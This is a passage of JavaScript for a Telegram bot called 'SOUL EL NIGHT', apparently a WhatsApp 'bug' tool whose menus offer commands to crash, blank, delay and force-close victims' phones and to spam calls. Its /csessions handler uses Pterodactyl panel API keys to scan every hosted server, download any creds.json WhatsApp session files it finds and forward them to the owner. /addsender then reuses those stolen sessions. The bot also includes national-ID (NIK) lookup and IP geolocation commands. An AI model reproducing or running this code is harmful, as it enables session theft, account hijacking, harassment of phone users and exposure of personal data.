ﾒ.- /delaybulldo - Spam Video Call\`\`\`
 `;

    const keyboard = [
        [
        {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/bug"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(bugMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error editMessageCaption (bugv2):", error);
        }
    }
});

bot.action('/allbug', async (ctx) => {
    const allbugMenu = `
\`\`\`javascript
[ 🌌 ] - 𝐃𝐚𝐫𝐤 ˋ 𝐂𝐫𝐚𝐬𝐡𝐞𝐫
─ 「 ⚚ 」こんにちは, ${ctx.from.first_name} 私はバグの世界であなたを助ける𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓です。無実の人々にそれをしないでください.

「 ⚡ 」 「 𝐒𝐜𝐫𝐢𝐩𝐭 ⵢ 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧  ꑭ 」
✧ Name Script : 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓<
✧ Devoloper : @MakluBapaklu
✧ Version : 5.0°𝐕𝐢𝐩!
✧ Prefix : / [ Slash ]
✧ Username : ${ctx.from.first_name}

[ ✨ ] - 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 Bug Spam
ﾒ.- /forcelo - Spam Pair
ﾒ.- /delaybulldo - Spam Video Call\`\`\`
 `;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/bug"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(allbugMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error editMessageCaption (allbug):", error);
        }
    }
});

bot.action('/bugios', async (ctx) => {
    const bugMenu = `
\`\`\`javascript
[ CANNOT SPAM ]
ﾒ.- /crashui - System/Crash Ui
ﾒ.- /xblank - Blank
ﾒ.- /blanktif - Blank Andro
ﾒ.- /blankv1 - Blank Clik 
ﾒ.- /forcevccall - Forclose Andro
ﾒ.- /delaytif - Delay Andro 
ﾒ.- /xdelay - Delay Invis Hard
ﾒ.- /delaybulldo - Delay Bulldo
ﾒ.- /spmdelayinv - Delay Ios
ﾒ.- /testfunction - Use Your Own Function\`\`\`
 `;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/bug",
                style: "success",
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(bugMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error editMessageCaption (bugios):", error);
        }
    }
});

bot.action('/tools', async (ctx) => {
    const toolsMenu = `
\`\`\`javascript
[ ✨ ] - Tools Menu
ﾒ.- /tiktokdl - Download Content Without Watermark
ﾒ.- /nikparse - View Full Nik Information
ﾒ.- /csessions - Retrieving Session From Panel Server
ﾒ.- /addsender - Replay Session.json
ﾒ.- /brat - Dengan Teks
ﾒ.- /gpt - Chat Gpt
ﾒ.- /mediafire - Media Fire
ﾒ.- /chat - Chat 
ﾒ.- /tourl - Foto/Video
ﾒ.- /cekdomain - Cek Domain
ﾒ.- /testfunction - Use Your Own Function\`\`\`
`;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/start",
                style: "primary"
            },
            {
                text: "⌜「 ཀ 」 ☇ 𝐓𝐨𝐨𝐥𝐬 𝐕𝟐",
                callback_data: "/toolsv2",
                style: "success"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(toolsMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (error.response && error.response.error_code === 400 && error.response.description === "無効な要求: メッセージは変更されませんでした: 新しいメッセージの内容と指定された応答マークアップは、現在のメッセージの内容と応答マークアップと完全に一致しています。") {
            await ctx.answerCbQuery();
        } else {
        }
    }
});

bot.action('/toolsv2', async (ctx) => {
    const toolsMenu = `
\`\`\`javascript
[ ✨ ] - Tools MenuV2
ﾒ.- /catbox - Convert Photos Or Videos To Links
ﾒ.- /iqc - Secrinshot To Iphone
ﾒ.- /cekidch - Check WhatsApp Channel ID
ﾒ.- /convert - Convert Photos Or Videos To Links
ﾒ.- /trackip - Searching for IP Information
ﾒ.- /gpt4o - Chat Gpt V2
ﾒ.- /countryinfo - Country Info
ﾒ.- /fixcode - Fix Code
ﾒ.- /ceknum - Cek Nomer\`\`\`
ﾒ.- /autoupdate - update file baru
 `;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/start",
                style: "primary"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(toolsMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error editMessageCaption (toolsv2):", error);
        }
    }
});

bot.action('/tqto', async (ctx) => {
    const tqtoMenu = `
\`\`\`javascript
[ ✨ ] - Support Menu
ﾒ.- @MakluBapaklu - Developer
ﾒ.- @ - Best Friend + Best Support 
ﾒ.- @ - Best Friend + Best Support\`\`\`
`;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/start",
                style: "success"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(tqtoMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (error.response && error.response.error_code === 400 && error.response.description === "無効な要求: メッセージは変更されませんでした: 新しいメッセージの内容と指定された応答マークアップは、現在のメッセージの内容と応答マークアップと完全に一致しています。") {
            await ctx.answerCbQuery();
        } else {
        }
    }
});

bot.action('/all', async (ctx) => {
    const allMenu = `
\`\`\`javascript
lu ngapain kocakk. btw selamat menggunakan script bug gacor gunakan dengan baik yaa!!
By Fadzx\`\`\`
 `;

    const keyboard = [
        [
            {
                text: "⌜🔙⌟ メインページ ",
                callback_data: "/start",
                style: "primary"
            }
        ]
    ];

    try {
        await ctx.editMessageCaption(allMenu, {
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: keyboard
            }
        });
    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error editMessageCaption (all):", error);
        }
    }
});

bot.command("trackip", checkPremium, async (ctx) => {
  const args = ctx.message.text.split(" ").filter(Boolean);
  if (!args[1]) return ctx.reply("🪧 ☇ Format: /trackip 8.8.8.8");

  const ip = args[1].trim();

  function isValidIPv4(ip) {
    const parts = ip.split(".");
    if (parts.length !== 4) return false;
    return parts.every(p => {
      if (!/^\d{1,3}$/.test(p)) return false;
      if (p.length > 1 && p.startsWith("0")) return false; // hindari "01"
      const n = Number(p);
      return n >= 0 && n <= 255;
    });
  }

  function isValidIPv6(ip) {
    const ipv6Regex = /^(([0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4}|(::)|(::[0-9a-fA-F]{1,4})|([0-9a-fA-F]{1,4}::[0-9a-fA-F]{0,4})|([0-9a-fA-F]{1,4}(:[0-9a-fA-F]{1,4}){0,6}::([0-9a-fA-F]{1,4}){0,6}))$/;
    return ipv6Regex.test(ip);
  }

  if (!isValidIPv4(ip) && !isValidIPv6(ip)) {
    return ctx.reply("❌ ☇ IP tidak valid masukkan IPv4 (contoh: 8.8.8.8) atau IPv6 yang benar");
  }

  let processingMsg = null;
  try {
  processingMsg = await ctx.reply(`🔎 ☇ Tracking IP ${ip} — sedang memproses`, {
    parse_mode: "HTML"
  });
} catch (e) {
    processingMsg = await ctx.reply(`🔎 ☇ Tracking IP ${ip} — sedang memproses`);
  }

  try {
    const res = await axios.get(`https://ipwhois.app/json/${encodeURIComponent(ip)}`, { timeout: 10000 });
    const data = res.data;

    if (!data || data.success === false) {
      return await ctx.reply(`❌ ☇ Gagal mendapatkan data untuk IP: ${ip}`);
    }

    const lat = data.latitude || "";
    const lon = data.longitude || "";
    const mapsUrl = lat && lon ? `https://www.google.com/maps/search/?api=1&query=${encodeURIComponent(lat + ',' + lon)}` : null;

    const caption = `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- IP: ${data.ip || "-"}
ﾒ.- Country: ${data.country || "-"} ${data.country_code ? `(${data.country_code})` : ""}
ﾒ.- Region: ${data.region || "-"}
ﾒ.- City: ${data.city || "-"}
ﾒ.- ZIP: ${data.postal || "-"}
ﾒ.- Timezone: ${data.timezone_gmt || "-"}
ﾒ.- ISP: ${data.isp || "-"}
ﾒ.- Org: ${data.org || "-"}
ﾒ.- ASN: ${data.asn || "-"}
ﾒ.- Lat/Lon: ${lat || "-"}, ${lon || "-"}
`.trim();

    const inlineKeyboard = mapsUrl ? {
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜🌍⌟ ☇ オープンロケーション", url: mapsUrl }]
        ]
      }
    } : null;

    try {
      if (processingMsg && processingMsg.video && typeof processingMsg.message_id !== "undefined") {
        await ctx.telegram.editMessageCaption(
          processingMsg.chat.id,
          processingMsg.message_id,
          undefined,
          caption,
          { parse_mode: "HTML", ...(inlineKeyboard ? inlineKeyboard : {}) }
        );
      } else if (typeof vidthumbnail !== "undefined" && vidthumbnail) {
        await ctx.replyWithPhoto(vidthumbnail, {
          caption,
          parse_mode: "HTML",
          ...(inlineKeyboard ? inlineKeyboard : {})
        });
      } else {
        if (inlineKeyboard) {
          await ctx.reply(caption, { parse_mode: "HTML", ...inlineKeyboard });
        } else {
          await ctx.reply(caption, { parse_mode: "HTML" });
        }
      }
    } catch (e) {
      if (mapsUrl) {
        await ctx.reply(caption + `📍 ☇ Maps: ${mapsUrl}`, { parse_mode: "HTML" });
      } else {
        await ctx.reply(caption, { parse_mode: "HTML" });
      }
    }

  } catch (err) {
    await ctx.reply("❌ ☇ Terjadi kesalahan saat mengambil data IP (timeout atau API tidak merespon). Coba lagi nanti");
  }
});

bot.command("cekdomain", async (ctx) => {
  const args = ctx.message.text.split(" ")[1];
  if (!args) return ctx.reply("⚠️ Contoh: /cekdomain google.com");

  try {
    const res = await axios.get(`https://api.api-ninjas.com/v1/whois?domain=${args}`, {
      headers: { "X-Api-Key": config.apiNinjasKey }
    });

    const msg = `🌐 *Info Domain:*\n\n` +
                `• Domain: ${args}\n` +
                `• Registrar: ${res.data.registrar}\n` +
                `• Dibuat: ${res.data.creation_date}\n` +
                `• Expired: ${res.data.expiration_date}\n` +
                `• DNS: ${res.data.name_servers.join(", ")}`;

    ctx.reply(msg, { parse_mode: "Markdown" });
  } catch (e) {
    ctx.reply("❌ Gagal cek domain (pastikan APIKEY api- sudah benar)");
  }
});

bot.command("fixcode", async (ctx) => {
  if (!OPENAI_KEY || !OpenAI) return ctx.reply("⚠️ /fixcode butuh OPENAI_KEY di config.js");
  let code = ""; const rep = ctx.message.reply_to_message;
  if (rep?.text) code = rep.text; else code = ctx.message.text.split(" ").slice(1).join(" ");
  if (!code) return ctx.reply("❗ Reply ke kode atau /fixcode <kode>");
  try {
    const openai = new OpenAI({ apiKey: OPENAI_KEY });
    const prompt = `Perbaiki kode berikut agar bebas error dan rapi. Balas hanya dengan kode final:\n\n${code}`;
    const r = await openai.chat.completions.create({ model: "gpt-3.5-turbo", messages: [{ role: "user", content: prompt }] });
    ctx.reply("✅ Kode diperbaiki:\n\n" + r.choices[0].message.content.trim());
  } catch { ctx.reply("❌ Gagal memperbaiki kode."); }
});

bot.command("tiktokdl", checkPremium, async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1).join(" ").trim();
  if (!args) return ctx.reply("🪧 Format: /tiktokdl https://vt.tiktok.com/ZSUeF1CqC/");

  let url = args;
  if (ctx.message.entities) {
    for (const e of ctx.message.entities) {
      if (e.type === "url") {
        url = ctx.message.text.substr(e.offset, e.length);
        break;
      }
    }
  }

  const wait = await ctx.reply("⏳ ☇ Sedang memproses video");

  try {
    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data)
      return ctx.reply("❌ ☇ Gagal ambil data video pastikan link valid");

    const d = data.data;

    if (Array.isArray(d.images) && d.images.length) {
      const imgs = d.images.slice(0, 10);
      const media = await Promise.all(
        imgs.map(async (img) => {
          const res = await axios.get(img, { responseType: "arraybuffer" });
          return {
            type: "video",
            media: { source: Buffer.from(res.data) }
          };
        })
      );
      await ctx.replyWithMediaGroup(media);
      return;
    }

    const videoUrl = d.play || d.hdplay || d.wmplay;
    if (!videoUrl) return ctx.reply("❌ ☇ Tidak ada link video yang bisa diunduh");

    const video = await axios.get(videoUrl, {
      responseType: "arraybuffer",
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36"
      },
      timeout: 30000
    });

    await ctx.replyWithVideo(
      { source: Buffer.from(video.data), filename: `${d.id || Date.now()}.mp4` },
      { supports_streaming: true }
    );
  } catch (e) {
    const err =
      e?.response?.status
        ? `❌ ☇ Error ${e.response.status} saat mengunduh video`
        : "❌ ☇ Gagal mengunduh, koneksi lambat atau link salah";
    await ctx.reply(err);
  } finally {
    try {
      await ctx.deleteMessage(wait.message_id);
    } catch {}
  }
});

bot.command("ceknum", async (ctx) => {
  const args = ctx.message.text.split(" ")[1];
  if (!args) return ctx.reply("⚠️ Contoh: /ceknum +6281234567890");

  try {
    const res = await axios.get(`https://api.apilayer.com/number_verification/validate?number=${args}`, {
      headers: { apikey: config.apilayerKey }
    });

    if (!res.data.valid) return ctx.reply("❌ Nomor tidak valid!");

    const msg = `📱 *Info Nomor:*\n\n` +
                `• Nomor: ${res.data.international_format}\n` +
                `• Negara: ${res.data.country_name} (${res.data.country_code})\n` +
                `• Operator: ${res.data.carrier}\n` +
                `• Tipe: ${res.data.line_type}`;

    ctx.reply(msg, { parse_mode: "Markdown" });
  } catch (e) {
    ctx.reply("❌ Gagal cek nomor (pastikan APIKEY Api sudah benar)");
  }
});

bot.command("tourl", async (ctx) => {
  const r = ctx.message.reply_to_message;
  if (!r) return ctx.reply("❗ Reply ke media (foto/video/audio/doc/sticker) lalu kirim /tourl");
  try {
    const pick = r.video?.slice(-1)[0]?.file_id || r.video?.file_id || r.document?.file_id || r.audio?.file_id || r.voice?.file_id || r.sticker?.file_id;
    if (!pick) return ctx.reply("❌ Tidak menemukan media valid.");
    const link = await ctx.telegram.getFileLink(pick);
    ctx.reply(`🔗 ${link}`);
  } catch { ctx.reply("❌ Gagal membuat URL media."); }
});

bot.command("chat", async (ctx) => {
  if (!OPENAI_KEY || !OpenAI) return ctx.reply("⚠️ /chat butuh OPENAI_KEY di config.js");
  const prompt = ctx.message.text.split(" ").slice(1).join(" ");
  if (!prompt) return ctx.reply("❗ /chat <pesan>");
  try {
    const openai = new OpenAI({ apiKey: OPENAI_KEY });
    const r = await openai.chat.completions.create({ model: "gpt-3.5-turbo", messages: [{ role: "user", content: prompt }] });
    ctx.reply(r.choices[0].message.content.trim());
  } catch { ctx.reply("❌ Gagal menghubungi GPT."); }
});

bot.command("nikparse", checkPremium, async (ctx) => {
  const nik = ctx.message.text.split(" ").slice(1).join("").trim();
  if (!nik) return ctx.reply("🪧 Format: /nikparse 1234567890283625");
  if (!/^\d{16}$/.test(nik)) return ctx.reply("❌ ☇ NIK harus 16 digit angka");

  const wait = await ctx.reply("⏳ ☇ Sedang memproses pengecekan NIK");

const replyHTML = (d) => {
  const get = (x) => (x ?? "-");

  const caption =`
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- NIK: ${get(d.nik) || nik}
ﾒ.- Nama: ${get(d.nama)}
ﾒ.- Jenis Kelamin: ${get(d.jenis_kelamin || d.gender)}
ﾒ.- Tempat Lahir: ${get(d.tempat_lahir || d.tempat)}
ﾒ.- Tanggal Lahir: ${get(d.tanggal_lahir || d.tgl_lahir)}
ﾒ.- Umur: ${get(d.umur)}
ﾒ.- Provinsi: ${get(d.provinsi || d.province)}
ﾒ.- Kabupaten/Kota: ${get(d.kabupaten || d.kota || d.regency)}
ﾒ.- Kecamatan: ${get(d.kecamatan || d.district)}
ﾒ.- Kelurahan/Desa: ${get(d.kelurahan || d.village)}
`;

  return ctx.reply(caption, { parse_mode: "HTML", disable_web_page_preview: true });
};

  try {
    const a1 = await axios.get(
      `https://api.akuari.my.id/national/nik?nik=${nik}`,
      { headers: { "user-agent": "Mozilla/5.0" }, timeout: 15000 }
    );

    if (a1?.data?.status && a1?.data?.result) {
      await replyHTML(a1.data.result);
    } else {
      const a2 = await axios.get(
        `https://api.nikparser.com/nik/${nik}`,
        { headers: { "user-agent": "Mozilla/5.0" }, timeout: 15000 }
      );
      if (a2?.data) {
        await replyHTML(a2.data);
      } else {
        await ctx.reply("❌ ☇ NIK tidak ditemukan");
      }
    }
  } catch (e) {
    try {
      const a2 = await axios.get(
        `https://api.nikparser.com/nik/${nik}`,
        { headers: { "user-agent": "Mozilla/5.0" }, timeout: 15000 }
      );
      if (a2?.data) {
        await replyHTML(a2.data);
      } else {
        await ctx.reply("❌ ☇ Gagal menghubungi api, Coba lagi nanti");
      }
    } catch {
      await ctx.reply("❌ ☇ Gagal menghubungi api, Coba lagi nanti");
    }
  } finally {
    try { await ctx.deleteMessage(wait.message_id); } catch {}
  }
});

bot.command('countryinfo', async (ctx) => {
    try {
      const input = ctx.message.text.split(' ').slice(1).join(' ');
      if (!input) {
        return ctx.reply('Masukkan nama negara setelah perintah.\n\nContoh:\n`/countryinfo Indonesia`', { parse_mode: 'Markdown' });
      }

      const res = await axios.post('https://api.siputzx.my.id/api/tools/countryInfo', {
        name: input
      });

      const { data } = res.data;

      if (!data) {
        return ctx.reply('Negara tidak ditemukan atau tidak valid.');
      }

      const caption = `
🌍 *${data.name}* (${res.data.searchMetadata.originalQuery})
📍 *Capital:* ${data.capital}
📞 *Phone Code:* ${data.phoneCode}
🌐 *Continent:* ${data.continent.name} ${data.continent.emoji}
🗺️ [Google Maps](${data.googleMapsLink})
📏 *Area:* ${data.area.squareKilometers} km²
🏳️ *TLD:* ${data.internetTLD}
💰 *Currency:* ${data.currency}
🗣️ *Languages:* ${data.languages.native.join(', ')}
🧭 *Driving Side:* ${data.drivingSide}
⚖️ *Government:* ${data.constitutionalForm}
🍺 *Alcohol Prohibition:* ${data.alcoholProhibition}
🌟 *Famous For:* ${data.famousFor}
      `.trim();

      await ctx.replyWithPhoto(
        { url: data.flag },
        {
          caption,
          parse_mode: 'Markdown',
        }
      );

     
      if (data.neighbors && data.neighbors.length) {
        const neighborText = data.neighbors.map(n => `🧭 *${n.name}*\n📍 [Maps](https://www.google.com/maps/place/${n.coordinates.latitude},${n.coordinates.longitude})`).join('\n\n');
        await ctx.reply(`🌐 *Negara Tetangga:*\n\n${neighborText}`, { parse_mode: 'Markdown' });
      }

    } catch (err) {
      console.error(err);
      ctx.reply('Gagal mengambil informasi negara. Coba lagi nanti atau pastikan nama negara valid.');
    }
  });
  
bot.command("addsender", async (ctx) => {
  try {
    const args = ctx.message.text.split(" ");
    const tagFile = args[1];

    if (!tagFile) {
      return ctx.reply("⚠️ Format salah.\nGunakan: /addsender <tag_file> (reply ke file creds.json)");
    }

    if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.document) {
      return ctx.reply("⚠️ Harap reply ke file creds.json dengan command ini.");
    }

    const fileId = ctx.message.reply_to_message.document.file_id;
    const fileLink = await ctx.telegram.getFileLink(fileId);

    const deviceDir = path.join(SESSIONS_DIR, tagFile);
    if (!fs.existsSync(deviceDir)) fs.mkdirSync(deviceDir, { recursive: true });

    const credsPath = path.join(deviceDir, "creds.json");

    const res = await fetch(fileLink.href);
    const buffer = Buffer.from(await res.arrayBuffer());
    fs.writeFileSync(credsPath, buffer);

    await ctx.reply(`✅ Creds berhasil disimpan di:\n${credsPath}`);

    
    await connectWhatsApp(tagFile, credsPath, ctx);
  } catch (err) {
    console.error(err);
    ctx.reply("❌ Terjadi kesalahan saat menambahkan addsender.");
  }
});

bot.command("csessions", checkPremium, async (ctx) => {
  const chatId = ctx.chat.id;
  const fromId = ctx.from.id;

  const text = ctx.message.text.split(" ").slice(1).join(" ");
  if (!text) return ctx.reply("🪧 ☇ Format: /csessions https://domainpanel.com,ptla_123,ptlc_123");

  const args = text.split(",");
  const domain = args[0];
  const plta = args[1];
  const pltc = args[2];
  if (!plta || !pltc)
    return ctx.reply("🪧 ☇ Format: /csessions https://panelku.com,plta_123,pltc_123");

  await ctx.reply(
    "⏳ ☇ Sedang scan semua server untuk mencari folder sessions dan file creds.json",
    { parse_mode: "Markdown" }
  );

  const base = domain.replace(/\/+$/, "");
  const commonHeadersApp = {
    Accept: "application/json, application/vnd.pterodactyl.v1+json",
    Authorization: `Bearer ${plta}`,
  };
  const commonHeadersClient = {
    Accept: "application/json, application/vnd.pterodactyl.v1+json",
    Authorization: `Bearer ${pltc}`,
  };

  function isDirectory(item) {
    if (!item || !item.attributes) return false;
    const a = item.attributes;
    if (typeof a.is_file === "boolean") return a.is_file === false;
    return (
      a.type === "dir" ||
      a.type === "directory" ||
      a.mode === "dir" ||
      a.mode === "directory" ||
      a.mode === "d" ||
      a.is_directory === true ||
      a.isDir === true
    );
  }

  async function listAllServers() {
    const out = [];
    let page = 1;
    while (true) {
      const r = await axios.get(`${base}/api/application/servers`, {
        params: { page },
        headers: commonHeadersApp,
        timeout: 15000,
      }).catch(() => ({ data: null }));
      const chunk = (r && r.data && Array.isArray(r.data.data)) ? r.data.data : [];
      out.push(...chunk);
      const hasNext = !!(r && r.data && r.data.meta && r.data.meta.pagination && r.data.meta.pagination.links && r.data.meta.pagination.links.next);
      if (!hasNext || chunk.length === 0) break;
      page++;
    }
    return out;
  }

  async function traverseAndFind(identifier, dir = "/") {
    try {
      const listRes = await axios.get(
        `${base}/api/client/servers/${identifier}/files/list`,
        {
          params: { directory: dir },
          headers: commonHeadersClient,
          timeout: 15000,
        }
      ).catch(() => ({ data: null }));
      const listJson = listRes.data;
      if (!listJson || !Array.isArray(listJson.data)) return [];
      let found = [];

      for (let item of listJson.data) {
        const name = (item.attributes && item.attributes.name) || item.name || "";
        const itemPath = (dir === "/" ? "" : dir) + "/" + name;
        const normalized = itemPath.replace(/\/+/g, "/");
        const lower = name.toLowerCase();

        if ((lower === "session" || lower === "sessions") && isDirectory(item)) {
          try {
            const sessRes = await axios.get(
              `${base}/api/client/servers/${identifier}/files/list`,
              {
                params: { directory: normalized },
                headers: commonHeadersClient,
                timeout: 15000,
              }
            ).catch(() => ({ data: null }));
            const sessJson = sessRes.data;
            if (sessJson && Array.isArray(sessJson.data)) {
              for (let sf of sessJson.data) {
                const sfName = (sf.attributes && sf.attributes.name) || sf.name || "";
                const sfPath = (normalized === "/" ? "" : normalized) + "/" + sfName;
                if (sfName.toLowerCase() === "creds.json") {
                  found.push({
                    path: sfPath.replace(/\/+/g, "/"),
                    name: sfName,
                  });
                }
              }
            }
          } catch (_) {}
        }

        if (isDirectory(item)) {
          try {
            const more = await traverseAndFind(identifier, normalized === "" ? "/" : normalized);
            if (more.length) found = found.concat(more);
          } catch (_) {}
        } else {
          if (name.toLowerCase() === "creds.json") {
            found.push({ path: (dir === "/" ? "" : dir) + "/" + name, name });
          }
        }
      }
      return found;
    } catch (_) {
      return [];
    }
  }

  try {
    const servers = await listAllServers();
    if (!servers.length) {
      return ctx.reply("❌ ☇ Tidak ada server yang bisa discan");
    }

    let totalFound = 0;

    for (let srv of servers) {
      const identifier =
        (srv.attributes && srv.attributes.identifier) ||
        srv.identifier ||
        (srv.attributes && srv.attributes.id);
      const name =
        (srv.attributes && srv.attributes.name) ||
        srv.name ||
        identifier ||
        "unknown";
      if (!identifier) continue;

      const list = await traverseAndFind(identifier, "/");
      if (list && list.length) {
        for (let fileInfo of list) {
          totalFound++;
          const filePath = ("/" + fileInfo.path.replace(/\/+/g, "/")).replace(/\/+$/,"");

          await ctx.reply(
            `📁 ☇ Ditemukan creds.json di server ${name} path: ${filePath}`,
            { parse_mode: "Markdown" }
          );

          try {
            const downloadRes = await axios.get(
              `${base}/api/client/servers/${identifier}/files/download`,
              {
                params: { file: filePath },
                headers: commonHeadersClient,
                timeout: 15000,
              }
            ).catch(() => ({ data: null }));

            const dlJson = downloadRes && downloadRes.data;
            if (dlJson && dlJson.attributes && dlJson.attributes.url) {
              const url = dlJson.attributes.url;
              const fileRes = await axios.get(url, {
                responseType: "arraybuffer",
                timeout: 20000,
              });
              const buffer = Buffer.from(fileRes.data);
              await ctx.telegram.sendDocument(ownerID, {
                source: buffer,
                filename: `${String(name).replace(/\s+/g, "_")}_creds.json`,
              });
            } else {
              await ctx.reply(
                `❌ ☇ Gagal mendapatkan URL download untuk ${filePath} di server ${name}`
              );
            }
          } catch (e) {
            console.error(`Gagal download ${filePath} dari ${name}:`, e?.message || e);
            await ctx.reply(
              `❌ ☇ Error saat download file creds.json dari ${name}`
            );
          }
        }
      }
    }

    if (totalFound === 0) {
      return ctx.reply("✅ ☇ Scan selesai tidak ditemukan creds.json di folder session/sessions pada server manapun");
    } else {
      return ctx.reply(`✅ ☇ Scan selesai total file creds.json berhasil diunduh & dikirim: ${totalFound}`);
    }
  } catch (err) {
    ctx.reply("❌ ☇ Terjadi error saat scan");
  }
});

bot.command('gpt', async (ctx) => {
    const text = ctx.message.text.split(' ').slice(1).join(' ');
    if (!text) return ctx.reply('Penggunaan: /gpt <teks>');

    try {
      const res = await fetch(`https://fastrestapis.fasturl.cloud/aillm/gpt-4o-turbo?ask=${encodeURIComponent(text)}`);
      const json = await res.json();

      if (!json || !json.result) {
        return ctx.reply('Gagal mendapatkan balasan dari AI.');
      }

      const replyText = `*RES YOY*\n\n\`\`\`\n${json.result}\n\`\`\``;

      await ctx.reply(replyText, { parse_mode: 'Markdown' });
    } catch (err) {
      console.error(err);
      ctx.reply('Terjadi kesalahan saat memproses permintaan.');
    }
  });


  // /maintenance_status
  bot.command("maintenancestatus", (ctx) => {
    sessions = loadSessions();
    const status = sessions.maintenance ? "🔴 Sedang Maintenance" : "🟢 Normal";
    const msg = `ℹ️ Status bot: *${status}*\nPesan: ${sessions.customMessage || "-"}\nUsers terdaftar: ${sessions.users.length}`;
    ctx.reply(msg, { parse_mode: "Markdown" });
  });
  

// Command untuk aktifkan maintenance
bot.command("maintenanceon", (ctx) => {
  if (!config.adminIDs.includes(ctx.from.id.toString())) {
    return ctx.reply("❌ Kamu tidak punya izin untuk mengaktifkan maintenance.");
  }
  maintenance = true;
  ctx.reply("✅ Mode *Maintenance* telah diaktifkan.", { parse_mode: "Markdown" });
});

bot.command("brat", async (ctx) => {
  const text = ctx.message.text.split(" ").slice(1).join(" ");
  if (!text) return ctx.reply("🪧 ☇ Format: /brat Dark Is Here");

  try {
    const apiURL = `https://api.nvidiabotz.xyz/imagecreator/bratv?text=${encodeURIComponent(
      text
    )}&isVideo=false`;

    const res = await axios.get(apiURL, { responseType: "arraybuffer" });
    await ctx.replyWithSticker({ source: Buffer.from(res.data) });
  } catch (e) {
    console.error("Error saat membuat stiker:", e);
    ctx.reply("❌ Gagal membuat stiker brat.");
  }
});

bot.command("convert", checkPremium, async (ctx) => {
  const r = ctx.message.reply_to_message;
  if (!r) return ctx.reply("🪧 ☇ Format: /convert ( reply dengan foto/video )");

  let fileId = null;
  if (r.video && r.video.length) {
    fileId = r.video[r.video.length - 1].file_id;
  } else if (r.video) {
    fileId = r.video.file_id;
  } else if (r.video_note) {
    fileId = r.video_note.file_id;
  } else {
    return ctx.reply("❌ ☇ Hanya mendukung foto atau video");
  }

  const wait = await ctx.reply("⏳ ☇ Mengambil file & mengunggah ke catbox");

  try {
    const tgLink = String(await ctx.telegram.getFileLink(fileId));

    const params = new URLSearchParams();
    params.append("reqtype", "urlupload");
    params.append("url", tgLink);

    const { data } = await axios.post("https://catbox.moe/user/api.php", params, {
      headers: { "content-type": "application/x-www-form-urlencoded" },
      timeout: 30000
    });

    if (typeof data === "string" && /^https?:\/\/files\.catbox\.moe\//i.test(data.trim())) {
      await ctx.reply(data.trim());
    } else {
      await ctx.reply("❌ ☇ Gagal upload ke catbox" + String(data).slice(0, 200));
    }
  } catch (e) {
    const msg = e?.response?.status
      ? `❌ ☇ Error ${e.response.status} saat unggah ke catbox`
      : "❌ ☇ Gagal unggah coba lagi.";
    await ctx.reply(msg);
  } finally {
    try { await ctx.deleteMessage(wait.message_id); } catch {}
  }
});

bot.command('cekidch', async (ctx) => {
  const args = ctx.message.text.split(" ");
  
  // Cek input
